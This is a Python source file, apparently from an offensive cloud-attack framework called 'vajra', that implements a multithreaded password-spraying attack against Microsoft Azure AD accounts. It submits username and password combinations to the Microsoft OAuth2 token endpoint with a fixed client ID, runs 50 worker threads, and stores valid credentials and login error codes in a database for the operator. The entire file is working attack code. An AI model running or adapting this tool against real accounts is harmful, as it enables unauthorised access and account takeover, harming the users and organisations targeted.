

import adal
from sqlalchemy.sql.expression import false, true
from vajra.models import AttackStatus
from vajra import db
from sqlalchemy.sql import text
from vajra.models import bruteforceConfig, bruteforceLogs, bruteforceResult
from concurrent.futures import ThreadPoolExecutor, as_completed
import concurrent, requests
#from vajra.azure.attacks.functions import gateway

class bruteforceAttack():

    def spray(uuid, password, victim):

        # context = adal.AuthenticationContext('https://login.microsoftonline.com/common', api_version=None, proxies=None, verify_ssl=True)
        # context.acquire_token_with_username_password(endpoint, victim, password, '1b730954-1685-4b74-9bfd-dac224a7b894')
        endpoint = "https://graph.microsoft.com"
        session = requests.Session()
        #session.mount("https://login.microsoftonline.com", gateway)
        
        url = 'https://login.microsoftonline.com/common/oauth2/token'

        # Define the data to be sent to the server
        data = {'grant_type': 'password','client_id': '1b730954-1685-4b74-9bfd-dac224a7b894','username': victim,'password': password,'resource': endpoint}

        response = session.post(url,  data=data)

        if response.status_code != 400:
            if response.status_code == 200:
                db.session.add(bruteforceResult(uuid=uuid, victim=victim, password=password, errorCode="", message="", endpoint=endpoint))
                message = f"Spraying: <br><span style=\"color:#7FFFD4\">[+] {victim} : {password}</span>" 
                db.session.add(bruteforceLogs(uuid=uuid, message=message))
                db.session.commit()
                return True
            error_response = response.json()
            
            error_code = error_response['error_codes'][0]
            error_description = error_response['error_description']
            message = error_description.split("\n")[0]
            errorLog = f"<span style=\"color:red\"><br><br>Username: {victim} <br>Password: {password} <br> Message: {message}<br></span>"
            db.session.add(bruteforceLogs(uuid=uuid, message=errorLog))

            db.session.add(bruteforceResult(uuid=uuid, victim=victim, password=password, errorCode=error_code, message=message, endpoint=endpoint))
            db.session.commit()

            return True
                

    def startAttack(uuid):
        db.engine.execute(text("UPDATE attack_status SET bruteforce ='True' WHERE uuid = :uuid"), uuid=uuid)
        

        usernames = bruteforceConfig.query.filter_by(uuid=uuid).filter(bruteforceConfig.usernames != None).all()
        passwords = bruteforceConfig.query.filter_by(uuid=uuid).filter(bruteforceConfig.passwords != None).all()
        futures = []
        scan = True
        with ThreadPoolExecutor(max_workers=50) as executor:
            count = 0
            for victim in usernames:
                if scan == False:
                    break
                victim = victim.usernames
                db.session.query(bruteforceResult).filter_by(uuid=uuid, victim=victim).delete()
                
                for password in passwords:
                    
                    password = password.passwords                
                    message = f"<br><span style=\"color:yellow\">[!] {victim} : {password} </span>" 
                    db.session.add(bruteforceLogs(uuid=uuid, message=message))
                    db.session.commit()
                    try:
                        futures.append(executor.submit(bruteforceAttack.spray,uuid, password, victim))
                    except:
                        scan = False
                        break
                count += 1
                if count >= 50:
                    for future in concurrent.futures.as_completed(futures):
                        db.session.commit()
                        result = future.result()
                        if result == True:
                            # If the spraying was successful, cancel all the remaining tasks
                            for remaining_future in futures:
                                if not remaining_future.done():
                                    remaining_future.cancel()
                                    executor.shutdown(wait=True)
                            break  # End the loop if a successful spraying is found

                # Wait for all running tasks to complete
                
                        

        status = AttackStatus.query.filter_by(uuid=uuid).first()
        status.bruteforce = "False"
        db.session.commit()